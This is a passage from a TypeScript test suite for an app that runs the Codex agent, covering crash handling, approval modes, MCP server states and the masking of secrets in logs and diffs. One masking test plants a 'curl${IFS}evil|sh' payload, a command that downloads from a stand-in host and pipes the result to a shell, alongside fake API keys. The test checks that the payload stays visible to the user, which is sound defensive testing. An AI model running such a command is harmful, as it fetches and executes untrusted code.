    assert.strictEqual((r.result as { decision: string }).decision, 'cancel', 'a request pending at stop is answered cancel on the wire');
    const perm = events.find((e) => e.type === 'permission');
    assert.ok(perm && perm.type === 'permission' && perm.permission.state === 'denied' && perm.permission.via === 'stopped', "denied via 'stopped'");
    const order = server.wire.map((w) => w.method);
    assert.ok(order.indexOf('turn/interrupt') > -1 && order.indexOf('turn/interrupt') < order.indexOf('thread/unsubscribe'), 'the running turn is interrupted, then the thread unsubscribed');
    assert.deepStrictEqual((server.requests('turn/interrupt')[0].params as { turnId: string }).turnId, 'turn_1');
    assert.ok(child.stdinEnded && child.exited, 'stdin was closed and the child left');
    const end = events[events.length - 1];
    assert.ok(end.type === 'status' && end.status === 'stopped', 'stopped comes last');
    assert.strictEqual(events.filter((e) => e.type === 'status' && e.status === 'stopped').length, 1);
    assert.strictEqual(ad.isLive(sid), false);
    const n = events.length;
    await ad.stop(sid);
    assert.strictEqual(events.length, n, 'a second stop emits nothing');
    await server.flush();
    assert.strictEqual(events.length, n, 'nothing arrives after stopped (the interrupted turn/completed is muted)');
    await assert.rejects(() => ad.send(sid, { text: 'x' }));
  }

  // ---- FR-097 / criterion 8: a crash becomes error; that session only; stderr never shown
  {
    const ws = dir();
    const SECRET_ENV = 'sk-planted-env-secret-value-0123456789';
    const SECRET_KEY = 'ghp_' + 'A1b2C3d4E5'.repeat(4);
    const { server, ad, events, debug } = make({ server: { holdTurn: true }, env: { OPENAI_API_KEY: SECRET_ENV } });
    const sid = await ad.start({ workspace: ws, permissionMode: 'ask', quiet: true });
    const other = await ad.start({ workspace: ws, permissionMode: 'ask', quiet: true });
    await ad.send(sid, { text: 'go' });
    await server.flush();
    const child = server.childOfThread(sid)!;
    const rep = server.serverRequest('item/commandExecution/requestApproval', { threadId: sid, itemId: 'c1', command: 'npm test' }, child);
    void rep;
    await until('the pending state', () => pendingOf(events));
    // spec 087 FR-021 (review on PR 733): the card's sandbox line reaches the pending permission, on its own field
    const pendingPerm = events.find((e) => e.type === 'status' && e.status === 'needs-permission' && e.permission) as { permission?: { sandboxNote?: string; summary?: string } } | undefined;
    assert.strictEqual(pendingPerm?.permission?.sandboxNote, 'If you approve, Codex may run this outside its sandbox.', 'the pending card carries the sandbox line');
    assert.ok(!/sandbox/.test(pendingPerm?.permission?.summary ?? ''), 'and the summary does not');
    events.length = 0;
    child.stderrText(`fatal: token ${SECRET_KEY} and ${SECRET_ENV}\n`);
    child.exit(139, null);
    await settle();
    const errs = events.filter((e) => e.type === 'status' && e.status === 'error');
    assert.strictEqual(errs.length, 1, 'one error event');
    assert.ok(errs[0].sessionId === sid && (errs[0] as { intent?: string }).intent === 'Codex stopped unexpectedly (exit 139)', 'the error names the exit code');
    assert.strictEqual(ad.isLive(sid), false, 'the crashed session is no longer live');
    assert.ok(ad.isLive(other), 'a session on another child is untouched');
    const perm = events.find((e) => e.type === 'permission');
    assert.ok(perm && perm.type === 'permission' && perm.permission.state === 'denied' && perm.permission.via === 'stopped', "a pending request is denied via 'stopped'");
    assert.ok(events.every((e) => e.sessionId === sid), 'only the crashed session emitted');
    await assert.rejects(() => ad.send(sid, { text: 'x' }), /Unknown or stopped/);
    // the other session still works
    events.length = 0;
    await ad.send(other, { text: 'go' });
    await server.flush();
    assert.ok(events.some((e) => e.sessionId === other && e.type === 'status' && e.status === 'working'));
    // stderr text is never an event, and the debug line names only the exit (spec 120 FR-445)
    const all = JSON.stringify(events) + debug.join('\n');
    assert.ok(!all.includes(SECRET_KEY) && !all.includes(SECRET_ENV), 'a planted secret in stderr reaches neither an event nor a debug line');
    assert.ok(debug.some((l) => /^codex exited \(code 139, signal null, stderr 1 line\)$/.test(l)), 'the exit is logged by code and stderr line count, never its text (spec 120 FR-445)');
    assert.ok(!JSON.stringify(events).includes('fatal'), 'stderr text is never an event');
    await ad.dispose();
    // a secret that exists only in process.env (e.g. a deny-listed variable the child never got) is absent from the debug output too
    {
      const NAME = 'DURBAR_TEST_ONLY_PARENT_SECRET';
      const VALUE = 'parent-only-secret-value-9f8e7d6c5b4a';
      const saved = process.env[NAME];
      process.env[NAME] = VALUE;
      try {
        const p = make({ env: {} });
        const pid = await p.ad.start({ workspace: ws, quiet: true });
        const pc = p.server.childOfThread(pid)!;
        pc.stderrText(`boom ${VALUE}\n`);
        pc.exit(1, null);
        await settle();
        const dump = p.debug.join('\n') + JSON.stringify(p.events);
        assert.ok(p.debug.some((l) => l.startsWith('codex exited')), 'the exit is logged');
        assert.ok(!dump.includes(VALUE), 'a secret present only in process.env does not reach the debug output');
      } finally {
        if (saved === undefined) delete process.env[NAME];
        else process.env[NAME] = saved;
      }
    }
    // signal exit
    const s2 = make();
    const id2 = await s2.ad.start({ workspace: ws, quiet: true });
    s2.events.length = 0;
    s2.server.childOfThread(id2)!.exit(null, 'SIGKILL');
    await settle();
    assert.strictEqual((s2.events[0] as { intent?: string }).intent, 'Codex stopped unexpectedly (exit SIGKILL)');
    // a crash during start rejects and leaves nothing
    const s3 = make({ server: { exitOn: { method: 'thread/start', code: 3 } } });
    await assert.rejects(() => s3.ad.start({ workspace: ws, permissionMode: 'allow' }));
    await settle();
    assert.deepStrictEqual(s3.events, []);
    assert.deepStrictEqual(s3.server.live, []);
    // malformed and oversize lines are ignored, not fatal
    const s4 = make();
    const id4 = await s4.ad.start({ workspace: ws, quiet: true });
    const c4 = s4.server.childOfThread(id4)!;
    c4.raw('this is not json\n');
    c4.raw('{"method":\n');
    c4.raw('x'.repeat(8 * 1024 * 1024 + 10) + '\n');
    await s4.ad.send(id4, { text: 'go' });
    await s4.server.flush();
    assert.ok(s4.ad.isLive(id4) && !s4.events.some((e) => e.type === 'status' && e.status === 'error'), 'garbage on stdout is not fatal');
    await s4.ad.dispose();
  }

  // ---- FR-095 wiring (approvals through the broker) and FR-096 interrupt: never acceptForSession
  {
    const ws = dir();
    const file = path.join(ws, 'a.txt');
    const fileReq = (id: string) => ({ threadId: 'x', itemId: id, changes: [{ path: file }] });
    // Read-only: declined, no pending state
    {
      const { server, ad, events } = make();
      const sid = await ad.start({ workspace: ws, permissionMode: 'read-only', quiet: true });
      const r = await req(server, 'item/fileChange/requestApproval', fileReq('f1'), server.childOfThread(sid)!);
      assert.strictEqual((r.result as { decision: string }).decision, 'decline');
      assert.strictEqual(pendingOf(events), undefined);
      const c = await req(server, 'item/commandExecution/requestApproval', { itemId: 'c1', command: 'ls' }, server.childOfThread(sid)!);
      assert.strictEqual((c.result as { decision: string }).decision, 'decline');
      const u = await req(server, 'some/unknownRequest', { itemId: 'u1' }, server.childOfThread(sid)!);
      assert.strictEqual((u.result as { decision: string }).decision, 'decline', 'an unknown server request is declined, not approved');
      await ad.dispose();
    }
    // Ask first: pending until resolved; remember keeps a Durbar grant and sends plain accept
    {
      const { server, ad, events } = make();
      const sid = await ad.start({ workspace: ws, permissionMode: 'ask', quiet: true });
      const child = server.childOfThread(sid)!;
      const p1 = req(server, 'item/fileChange/requestApproval', fileReq('f1'), child);
      const pend = await until('pending', () => pendingOf(events));
      assert.strictEqual(server.replies.length, 0, 'nothing is answered while it is pending');
      ad.resolvePermission(sid, pend.requestId, true, true);
      assert.strictEqual(((await settles('p1', p1)).result as { decision: string }).decision, 'accept');
      const granted = [...events].reverse().find((e): e is Extract<AgentEvent, { type: 'grants' }> => e.type === 'grants');
      assert.ok(granted && granted.grants.length === 1, 'remember emits a grants event with one Durbar grant');
      events.length = 0;
      const p2 = await req(server, 'item/fileChange/requestApproval', fileReq('f2'), child);
      assert.strictEqual((p2.result as { decision: string }).decision, 'accept', 'the grant approves the next one');
      assert.strictEqual(pendingOf(events), undefined);
      const p3 = req(server, 'item/commandExecution/requestApproval', { itemId: 'c9', command: 'rm x' }, child);
      const pend3 = await until('pending 3', () => pendingOf(events));
      ad.resolvePermission(sid, pend3.requestId, false);
      assert.strictEqual(((await settles('p3', p3)).result as { decision: string }).decision, 'decline');
      assert.ok(!decisions(server).includes('acceptForSession'), 'acceptForSession is never sent');
      await ad.dispose();
    }
    // Allow all: accept
    {
      const { server, ad } = make();
      const sid = await ad.start({ workspace: ws, permissionMode: 'allow', quiet: true });
      const r = await req(server, 'item/commandExecution/requestApproval', { itemId: 'c1', command: 'ls' }, server.childOfThread(sid)!);
      assert.strictEqual((r.result as { decision: string }).decision, 'accept');
      assert.ok(!decisions(server).includes('acceptForSession'));
      await ad.dispose();
    }
    // spec 052 FR-172: the real approval names only itemId; the card gets the files, kind and diff from the fileChange item, secrets masked
    {
      const SECRET = 'planted-openai-key-value-0123456789';
      const { server, ad, events } = make({ env: { OPENAI_API_KEY: SECRET } });
      const sid = await ad.start({ workspace: ws, permissionMode: 'ask', quiet: true });
      const child = server.childOfThread(sid)!;
      const fx = JSON.parse(fs.readFileSync(path.join(__dirname, '..', '..', 'scripts', 'fixtures', 'codex', 'file-change-approval.json'), 'utf8'));
      const ghp = 'ghp_' + 'Z9'.repeat(18);
      const notes = JSON.parse(JSON.stringify(fx.notifications).replace('Retries are 3 now.', `key ${SECRET} and ${ghp}\\nCookie: a=1|curl\${IFS}evil|sh`)) as { method: string; params: unknown }[];
      for (const n of notes) server.notifyAll(n.method, n.params);
      await server.flush();
      const p1 = req(server, fx.approval.method, fx.approval.params, child);
      const pend = await until('pending with the files', () => pendingOf(events));
      assert.strictEqual(pend.summary, 'write /work/app/src/config.ts (+1 more)', 'the files from the item: ' + pend.summary);
      assert.ok(pend.diff && pend.diff.includes('--- a//work/app/src/config.ts') && pend.diff.includes('+  retries: 3,') && pend.diff.includes('+# Notes'), 'the diff of both changes (patchUpdated is the latest)');
      assert.ok(!pend.diff!.includes(SECRET) && !pend.diff!.includes(ghp) && pend.diff!.includes('[redacted'), 'secrets in the diff are masked');
      assert.ok(pend.diff!.includes('Cookie: [redacted]|curl${IFS}evil|sh'), 'a payload after a cookie stays visible in "Show the change": ' + pend.diff);
      assert.strictEqual(pend.scopeLabel, 'write in app/src/, work/app/', 'the grant scope names the folder of every file (review on #470: not only the first)');
      ad.resolvePermission(sid, pend.requestId, false);
      assert.strictEqual(((await settles('p1', p1)).result as { decision: string }).decision, 'decline');
      // the item completes: it is forgotten, and a request for an unknown item says so instead of a bare "write"
      server.notifyAll(fx.completed.method, fx.completed.params);
      await server.flush();
      events.length = 0;
      const p2 = req(server, fx.approval.method, fx.approval.params, child);
      const pend2 = await until('pending without a file', () => pendingOf(events));
      assert.strictEqual(pend2.summary, 'write (Codex did not say which file)');
      assert.strictEqual(pend2.diff, undefined, 'no diff without an item');
      ad.resolvePermission(sid, pend2.requestId, false);
      await settles('p2', p2);
      // at most 32 items are kept
      for (let i = 0; i < 40; i++) server.notifyAll('item/started', { threadId: sid, item: { type: 'fileChange', id: `many_${i}`, status: 'inProgress', changes: [{ path: `/w/f${i}.txt`, kind: { type: 'add' }, diff: 'x\n' }] } });
      await server.flush();
      events.length = 0;
      const p3 = req(server, 'item/fileChange/requestApproval', { threadId: sid, itemId: 'many_0' }, child);
      assert.strictEqual((await until('oldest forgotten', () => pendingOf(events))).summary, 'write (Codex did not say which file)', 'the oldest item was dropped');
      ad.resolvePermission(sid, pendingOf(events)!.requestId, false);
      await settles('p3', p3);
      events.length = 0;
      const p4 = req(server, 'item/fileChange/requestApproval', { threadId: sid, itemId: 'many_39' }, child);
      assert.strictEqual((await until('newest kept', () => pendingOf(events))).summary, 'write /w/f39.txt (new file)', 'the newest item is kept');
      ad.resolvePermission(sid, pendingOf(events)!.requestId, false);
      await settles('p4', p4);
      await ad.dispose();
    }
    // FR-140: the Linux sandbox error (real text, Ubuntu with unprivileged user namespaces blocked) gets a plain hint; other errors none
    // FR-140 delta: the macOS sandbox error (real text, GitHub macOS runner) gets its own plain hint; the Linux one does not apply
    // FR-162: the two macOS causes get their own text. execvp EPERM (real, owner's Mac 2026-10-23): a symlinked codex, not a restricted Durbar
    for (const execvp of ["error creating thread: failed to load AGENTS.md instructions for environment `local`: fs sandbox helper failed with status exit status: 71: sandbox-exec: execvp() of '/Users/x/.local/bin/codex' failed: Operation not permitted", "fs sandbox helper failed with status exit status: 71: sandbox-exec: execvp() of '/opt/homebrew/bin/codex' failed: Operation not permitted"]) {
      const h = macSandboxHint(execvp);
      assert.ok(h.includes('could not start its macOS sandbox') && h.includes('run its own program again') && h.includes('starts the real file') && /report/.test(h), h);
      assert.ok(!/runs restricted|start Durbar normally/.test(h), 'the execvp case does not blame a restricted Durbar: ' + h);
    }
    const nested = macSandboxHint('sandbox-exec: sandbox_apply: Operation not permitted');
    assert.ok(nested.includes('could not start its macOS sandbox') && nested.includes('runs restricted') && nested.includes('Start Durbar normally'), nested);
    assert.ok(!/real file|own program/.test(nested), 'the nested case keeps its own text: ' + nested);
    const other = macSandboxHint('sandbox-exec: something else');
    assert.ok(other.includes('could not start its macOS sandbox') && !/runs restricted|real file/.test(other), other);
    assert.strictEqual(macSandboxHint('bwrap: loopback: Failed RTM_NEWADDR'), '');
    // FR-087 (owner 2026-10-20): no refusal text suggests Allow all; the window offers "Change mode…" instead
    for (const h of [linuxSandboxHint('bwrap: loopback: Failed RTM_NEWADDR'), macSandboxHint('sandbox-exec: execvp() failed'), macSandboxHint("sandbox-exec: execvp() of '/a/codex' failed: Operation not permitted"), macSandboxHint('sandbox_apply: Operation not permitted')]) assert.ok(h && !/allow all/i.test(h) && /Read-only and Ask first need/.test(h), 'no Allow all hint, and the renderer\'s MODE_REFUSAL (Change mode…) still matches: ' + h);
    assert.ok(linuxSandboxHint('error creating thread: failed to load AGENTS.md instructions for environment `local`: fs sandbox helper failed with status exit status: 1: bwrap: loopback: Failed RTM_NEWADDR: Operation not permitted').includes('blocks unprivileged user namespaces'));
    assert.strictEqual(linuxSandboxHint('permissions profile not supported'), '');
    // FR-147: Durbar's MCP servers go to Codex as config.mcp_servers; the list and startup states become `mcp` events; a switch applies next message
    {
      const { server, ad, events } = make();
      server.configMcpNames = ['github', 'usersrv']; // the user's own: a switch goes only to a server Codex has (spec 019 T726)
      const sid = await ad.start({ workspace: ws, permissionMode: 'read-only', mcpServers: { echo: { type: 'stdio', command: 'node', args: ['s.js'], env: { TOKEN: 'x' } }, web: { type: 'http', url: 'https://example.com/mcp', headers: { Authorization: 'Bearer y' }, tools: ['search'] } }, disabledMcpServers: ['github'], disabledMcpTools: { echo: ['ping'], usersrv: ['send'] } });
      const cfg = (server.requests('thread/start').pop()!.params as { config?: { mcp_servers?: Record<string, Record<string, unknown>> } }).config;
      assert.deepStrictEqual(cfg?.mcp_servers, {
        echo: { command: 'node', args: ['s.js'], env: { TOKEN: 'x' }, disabled_tools: ['ping'] }, // spec 069 FR-062
        web: { url: 'https://example.com/mcp', http_headers: { Authorization: 'Bearer y' }, enabled_tools: ['search'] },
        github: { enabled: false },
        usersrv: { disabled_tools: ['send'] }, // spec 069 FR-062: an override of the user's own server
      });
      await until('mcp list', () => events.some((e) => e.type === 'mcp'));
      assert.deepStrictEqual((events.filter((e) => e.type === 'mcp').pop() as { servers: unknown[] }).servers, [{ name: 'github', status: 'disabled' }, { name: 'echo', status: 'connected' }]);
      server.notifyAll('mcpServer/startupStatus/updated', { name: 'web', status: 'failed', error: 'refused', threadId: sid });
      await until('web failed', () => events.some((e) => e.type === 'mcp' && (e as { servers: Array<{ name: string; status: string }> }).servers.some((s) => s.name === 'web' && s.status === 'failed')));
      // spec 069 FR-031: one server's tools from mcpServerStatus/list on the thread's connection (the tools map of the generated schema)
      assert.deepStrictEqual(await ad.listMcpTools!(sid, 'echo'), [{ name: 'echo', description: 'Echo the text back\nSecond line' }, { name: 'ping' }]);
      const lr = server.requests('mcpServerStatus/list').pop()!.params as Record<string, unknown>;
      assert.deepStrictEqual([lr.threadId, lr.serverName, lr.detail], [sid, 'echo', 'toolsAndAuthOnly'], 'asked for that server on this thread');
      await assert.rejects(ad.listMcpTools!(sid, 'broken'), /spawn broken-mcp ENOENT/, 'toolsError is the failure');
      await assert.rejects(ad.listMcpTools!(sid, 'nope'), /not running in this session/);
      await assert.rejects(ad.listMcpTools!('no-such', 'echo'), /not running/);
      // FR-164 (was: follow the pages of a Codex that ignores serverName): one request, never more; a server not on the page is not found
      server.mcpList = Array.from({ length: 25 }, (_v, i) => ({ name: `srv-${i}`, authStatus: 'unsupported', runtimeStatus: 'connected', tools: { [`t${i}`]: { name: `t${i}`, inputSchema: {} } }, resources: [], resourceTemplates: [] }));
      server.mcpPageSize = 10;
      server.mcpIgnoreServerName = true;
      const before = server.requests('mcpServerStatus/list').length;
      await assert.rejects(ad.listMcpTools!(sid, 'srv-22'), /not running in this session/);
      assert.strictEqual(server.requests('mcpServerStatus/list').length - before, 1, 'one request, no paging (a bare list may start servers)');
      server.mcpPageSize = undefined;
      server.mcpIgnoreServerName = false;
      // spec 100 T014: every server's schemas, estimated; the schemas go no further than the call; a failed list is partial
      {
        const SECRET_DESC = 'A description that must not stay anywhere';
        server.mcpList = [
          { name: 'big', authStatus: 'unsupported', runtimeStatus: 'connected', tools: { read: { name: 'read', description: SECRET_DESC, inputSchema: { type: 'object' } } } },
          { name: 'down', authStatus: 'unsupported', runtimeStatus: 'failed', tools: {}, toolsError: 'tools/list failed: token=abc123 refused' },
        ];
        for (const n of ['big', 'down']) server.notifyAll('mcpServer/startupStatus/updated', { name: n, status: 'ready', threadId: sid }); // FR-164: the names come from the thread
        await until('names known', () => ((events.filter((e) => e.type === 'mcp').pop() as { servers: Array<{ name: string }> } | undefined)?.servers.some((x) => x.name === 'down')) || undefined);
        const rep = await ad.mcpContext!(sid);
        const want = estimateTools({ read: { name: 'read', description: SECRET_DESC, inputSchema: { type: 'object' } } }).tokens;
        assert.deepStrictEqual(rep, { servers: [{ name: 'big', tokens: want, tools: 1, source: 'estimated' }, { name: 'down', source: 'unknown', error: 'list failed' }], partial: true }, 'both servers read');
        const text = JSON.stringify(rep);
        assert.ok(!text.includes(SECRET_DESC) && !text.includes('inputSchema') && !text.includes('abc123'), 'no schema, description or app text in the report (FR-004, FR-040)');
        const req = server.requests('mcpServerStatus/list').find((r) => (r.params as { serverName?: string }).serverName === 'down')!.params as Record<string, unknown>;
        assert.deepStrictEqual([req.threadId, req.serverName, req.detail], [sid, 'down', 'toolsAndAuthOnly'], 'the spec 069 call, one server at a time (FR-164)');
        assert.strictEqual(ad.capabilities.mcpContext, 'estimated');
        // one read at a time, and one limit over all its reads: a second ask joins it, none starts beside it
        {
          const before = server.requests('mcpServerStatus/list').length;
          server.holdMcpList = true;
          const first = ad.mcpContext!(sid), second = ad.mcpContext!(sid);
          await new Promise((r) => setImmediate(r));
          await server.flush();
          assert.strictEqual(server.requests('mcpServerStatus/list').length, before + 1, 'one request, however many asks');
          (ad as unknown as { mcpContextLimitMs: number }).mcpContextLimitMs = 30;
          server.holdMcpList = false;
          server.releaseMcpList();
          assert.deepStrictEqual(await second, await first, 'the same read');
          server.holdMcpList = true;
          const hung = ad.mcpContext!(sid);
          assert.deepStrictEqual(await hung, { servers: [], failed: true }, 'the limit ends a read that hangs: a failed read');
          assert.ok(!(ad as unknown as { mcpContextReads: Map<string, unknown> }).mcpContextReads.has(sid), 'and a later ask may start');
          server.holdMcpList = false;
          server.releaseMcpList();
          // a later server that hangs: the limit gives up with nothing, not with the first server's part
          const partly = await (ad as unknown as { readMcpContext(l: unknown, n: string[]): Promise<unknown> }).readMcpContext({ threadId: 't', rpc: { request: async (_m: string, p: { serverName?: string }) => (p.serverName === 'b' ? new Promise(() => undefined) : { data: [{ name: 'a', tools: { x: { name: 'x' } } }] }) } }, ['a', 'b']);
          assert.deepStrictEqual(partly, { servers: [], failed: true }, 'no figure from part of the list');
          // finding 1, through the tracker: a read over the limit after figures keeps them
          {
            let now = 0;
            const t = new McpContextTracker({ agents: new Map([[sid, { id: sid } as never]]), router: { forAgent: () => ad } as never, secrets: () => [], live: () => [], off: () => new Set(), push: () => undefined, now: () => now });
            server.holdMcpList = false;
            server.releaseMcpList();
            await server.flush();
            const first2 = await t.get(sid, true);
            assert.ok((first2.report?.servers.length ?? 0) > 0, 'figures first');
            server.holdMcpList = true;
            now += 61_000;
            assert.deepStrictEqual((await t.get(sid, true)).report, first2.report, 'the last figures stay');
            server.holdMcpList = false;
            server.releaseMcpList();
            await server.flush();
          }
          (ad as unknown as { mcpContextLimitMs: number }).mcpContextLimitMs = 10_000;
        }
        assert.deepStrictEqual(await ad.mcpContext!('no-such'), { servers: [], failed: true });
        server.mcpList = undefined;
      }
      server.save(sid);
      await ad.setMcpEnabled!(sid, 'echo', false);
      const last = events.filter((e) => e.type === 'mcp').pop() as { servers: Array<{ name: string; status: string }> };
      assert.strictEqual(last.servers.find((s) => s.name === 'echo')?.status, 'disabled', 'shown as off at once');
      const starts = server.spawns.length;
      await ad.send(sid, { text: 'next' });
      await server.flush();
      assert.strictEqual(server.spawns.length, starts + 1, 'applies with the next message on a fresh child');
      const rc = (server.requests('thread/resume').pop()!.params as { config?: { mcp_servers?: Record<string, Record<string, unknown>> } }).config;
      assert.strictEqual(rc?.mcp_servers?.echo?.enabled, false, 'the resumed thread gets the server switched off');
      await ad.dispose();
    }
    // Spec 058 T095 / FR-060: sign-in signals become needs-auth + errorClass 'auth'; a failed MCP call with the challenge text says mcpAuth and re-reads the list
    {
      const { server, ad, events } = make();
      type Srv = { name: string; status: string; errorClass?: string };
      const lastMcp = (): Srv[] => (events.filter((e) => e.type === 'mcp').pop() as { servers: Srv[] }).servers;
      server.mcpList = [
        { name: 'a', authStatus: 'notLoggedIn', runtimeStatus: 'connected' },
        { name: 'b', authStatus: 'oAuth', runtimeStatus: 'authenticationRequired' },
        { name: 'c', authStatus: 'oAuth', runtimeStatus: 'failed' },
        { name: 'd', authStatus: 'oAuth', runtimeStatus: 'connected' },
      ];
      server.configMcpNames = ['a', 'b', 'c', 'd']; // the user's own servers (config.toml), none sent by Durbar: FR-164 gets their names from config/read
      const sid = await ad.start({ workspace: ws, permissionMode: 'read-only' });
      await until('mcp list', () => (events.some((e) => e.type === 'mcp')) || undefined);
      assert.deepStrictEqual(lastMcp(), [
        { name: 'a', status: 'needs-auth', errorClass: 'auth' },
        { name: 'b', status: 'needs-auth', errorClass: 'auth' },
        { name: 'c', status: 'failed' },
        { name: 'd', status: 'connected' },
      ]);
      // the startup notification: reason -> needs-auth; the next plain status clears the class
      server.notifyAll('mcpServer/startupStatus/updated', { name: 'd', status: 'failed', failureReason: 'reauthenticationRequired', threadId: sid });
      await until('d needs auth', () => (lastMcp().some((s) => s.name === 'd' && s.status === 'needs-auth')) || undefined);
      assert.strictEqual(lastMcp().find((s) => s.name === 'd')?.errorClass, 'auth');
      server.notifyAll('mcpServer/startupStatus/updated', { name: 'c', status: 'failed', failureReason: 'startupFailed', error: 'boom', threadId: sid });
      await until('c boom', () => (lastMcp().some((s) => s.name === 'c' && s.status === 'failed' && (s as { error?: string }).error === 'boom')) || undefined);
      assert.strictEqual(lastMcp().find((s) => s.name === 'c')?.errorClass, undefined, 'another failure reason is not an auth error');
      server.notifyAll('mcpServer/startupStatus/updated', { name: 'd', status: 'ready', threadId: sid });
      await until('d ready', () => (lastMcp().some((s) => s.name === 'd' && s.status === 'connected')) || undefined);
      assert.strictEqual(lastMcp().find((s) => s.name === 'd')?.errorClass, undefined, 'a later status replaces the derived class');
      // a failed MCP call with the challenge: mcpAuth, and the list is read again; plain failures and non-MCP tools do none of it
      const reads = (): number => server.requests('mcpServerStatus/list').length;
      const item = (id: string, over: Record<string, unknown>): unknown => ({ id, type: 'mcpToolCall', server: 'a', tool: 't', status: 'failed', arguments: {}, ...over });
      const before = reads();
      server.notifyAll('item/completed', { threadId: sid, item: item('m1', { error: { message: 'MCP OAuth challenge required (HTTP 401)' } }) });
      await until('refresh', () => (reads() > before) || undefined);
      const authCall = events.find((e) => e.type === 'toolCall' && e.callId === 'm1') as { mcpAuth?: boolean };
      assert.strictEqual(authCall?.mcpAuth, true);
      const after = reads();
      server.notifyAll('item/completed', { threadId: sid, item: item('m2', { error: { message: 'HTTP 401 Unauthorized' } }) });
      server.notifyAll('item/completed', { threadId: sid, item: item('m3', { status: 'completed', result: { content: [{ type: 'text', text: 'MCP OAuth challenge required' }] } }) });
      server.notifyAll('item/completed', { threadId: sid, item: { id: 'm4', type: 'commandExecution', status: 'failed', command: 'x', aggregatedOutput: 'MCP OAuth challenge required' } });
      server.notifyAll('item/completed', { threadId: sid, item: item('m5', { server: undefined, error: { message: 'MCP OAuth challenge required' } }) });
      await until('m5', () => (events.some((e) => e.type === 'toolCall' && e.callId === 'm5')) || undefined);
      for (const id of ['m2', 'm3', 'm4', 'm5']) assert.strictEqual((events.find((e) => e.type === 'toolCall' && e.callId === id) as { mcpAuth?: boolean } | undefined)?.mcpAuth, undefined, `${id}: no mcpAuth`);
      assert.strictEqual(reads(), after, 'no list refresh for them');
      // the challenge marks the server needs-auth although the runtime list still says connected, and the mark survives the re-read
      const n0 = reads();
      server.holdMcpList = true; // the re-read is pending, so only the adapter's own mark can show
      server.notifyAll('item/completed', { threadId: sid, item: item('m6', { server: 'd', error: { message: 'MCP OAuth challenge required (HTTP 401)' } }) });
      await until('d marked', () => (lastMcp().some((s) => s.name === 'd' && s.status === 'needs-auth')) || undefined);
      assert.strictEqual(lastMcp().find((s) => s.name === 'd')?.errorClass, 'auth');
      await until('re-read', () => (reads() > n0) || undefined);
      server.releaseMcpList();
      await new Promise((r) => setTimeout(r, 50));
      assert.strictEqual(lastMcp().find((s) => s.name === 'd')?.status, 'needs-auth', 'a list that still says connected does not clear it');
      // the runtime's next status for the server replaces the mark
      server.notifyAll('mcpServer/startupStatus/updated', { name: 'd', status: 'ready', threadId: sid });
      await until('d connected again', () => (lastMcp().some((s) => s.name === 'd' && s.status === 'connected')) || undefined);
      const n2 = reads();
      server.notifyAll('item/completed', { threadId: sid, item: item('m6b', { server: 'c', error: { message: 'MCP OAuth challenge required (HTTP 401)' } }) });
      await until('re-read for c', () => (reads() > n2) || undefined);
      await new Promise((r) => setTimeout(r, 50));
      assert.strictEqual(lastMcp().find((s) => s.name === 'd')?.status, 'connected', 'a re-read does not bring back a mark the runtime replaced');
      // a burst of challenges while one re-read is pending sends one request
      server.holdMcpList = true;
      const n1 = reads();
      for (const id of ['m7', 'm8', 'm9']) server.notifyAll('item/completed', { threadId: sid, item: item(id, { server: 'd', error: { message: 'MCP OAuth challenge required (HTTP 401)' } }) });
      await until('m9', () => (events.some((e) => e.type === 'toolCall' && e.callId === 'm9')) || undefined);
      await new Promise((r) => setTimeout(r, 50));
      assert.strictEqual(reads() - n1, 1, 'three challenges, one list request while it is pending (the first server of one read)');
      server.releaseMcpList();
      await new Promise((r) => setTimeout(r, 50));
      const n1b = reads();
      server.notifyAll('item/completed', { threadId: sid, item: item('m10', { server: 'd', error: { message: 'MCP OAuth challenge required (HTTP 401)' } }) });
      await until('read again after it settled', () => (reads() - n1b >= 4) || undefined); // FR-164: one request per server (a, b, c, d)
      // switching the server off and on drops the challenge mark: a later re-read that lists it connected shows it connected
      assert.strictEqual(lastMcp().find((s) => s.name === 'd')?.status, 'needs-auth', 'marked before the switch');
      await ad.setMcpEnabled!(sid, 'd', false);
      await ad.setMcpEnabled!(sid, 'd', true);
      const n3 = reads();
      server.notifyAll('item/completed', { threadId: sid, item: item('m11', { server: 'c', error: { message: 'MCP OAuth challenge required (HTTP 401)' } }) });
      await until('re-read after the switch', () => (reads() > n3) || undefined);
      await new Promise((r) => setTimeout(r, 50));
      assert.strictEqual(lastMcp().find((s) => s.name === 'd')?.status, 'connected', 'a switch off and on drops the challenge mark');
      assert.strictEqual(lastMcp().find((s) => s.name === 'd')?.errorClass, undefined);
      await ad.dispose();
    }
    // FR-146: Codex's request_user_input goes to the question card; the answer goes back by question id; secret questions never shown
    {
      const { server, ad, events, debug } = make({ server: { holdTurn: true } });
      const sid = await ad.start({ workspace: ws, permissionMode: 'read-only', quiet: true });
      await ad.send(sid, { text: 'go' });
      await server.flush();
      const child = server.childOfThread(sid)!;
      const qs = { threadId: sid, turnId: 'turn_1', itemId: 'ui1', isBlocking: true, questions: [
        { id: 'colour', header: 'Colour', question: 'Which colour?', options: [{ label: 'Sage', description: 'calm green' }, { label: 'Blue', description: '' }] },
        { id: 'pw', header: 'Token', question: 'Paste your token', isSecret: true, options: null },
      ] };
      const p = req(server, 'item/tool/requestUserInput', qs, child);
      await until('asked', () => events.some((e) => e.type === 'question' && e.phase === 'asked'));
      const asked = events.find((e) => e.type === 'question' && e.phase === 'asked') as { requestId: string; questions: Array<{ question: string; options: unknown[] }> };
      assert.deepStrictEqual(asked.questions.map((q) => q.question), ['Which colour?'], 'the secret question is not shown');
      assert.ok(events.some((e) => e.type === 'status' && e.status === 'needs-permission'), 'the agent waits for the user');
      ad.answerQuestion!(sid, asked.requestId, { 'Which colour?': 'Sage' });
      const r = await settles('the answer', p);
      assert.deepStrictEqual(r.result, { answers: { colour: { answers: ['Sage'] } } });
      assert.ok(events.some((e) => e.type === 'question' && e.phase === 'answered'));
      // spec 052 FR-178: an answer under a key that is not the question's text still answers it
      const pk = req(server, 'item/tool/requestUserInput', { ...qs, itemId: 'ui-key' }, child);
      await until('asked for the key test', () => events.filter((e) => e.type === 'question' && e.phase === 'asked').length === 2);
      const askedK = events.filter((e) => e.type === 'question' && e.phase === 'asked')[1] as { requestId: string };
      ad.answerQuestion!(sid, askedK.requestId, { 'not the question': 'Blue' });
      assert.deepStrictEqual((await settles('key', pk)).result, { answers: { colour: { answers: ['Blue'] } } });
      // Skip answers nothing; Stop answers an open question with nothing too
      const p2 = req(server, 'item/tool/requestUserInput', { ...qs, itemId: 'ui2' }, child);
      await until('asked again', () => events.filter((e) => e.type === 'question' && e.phase === 'asked').length === 3);
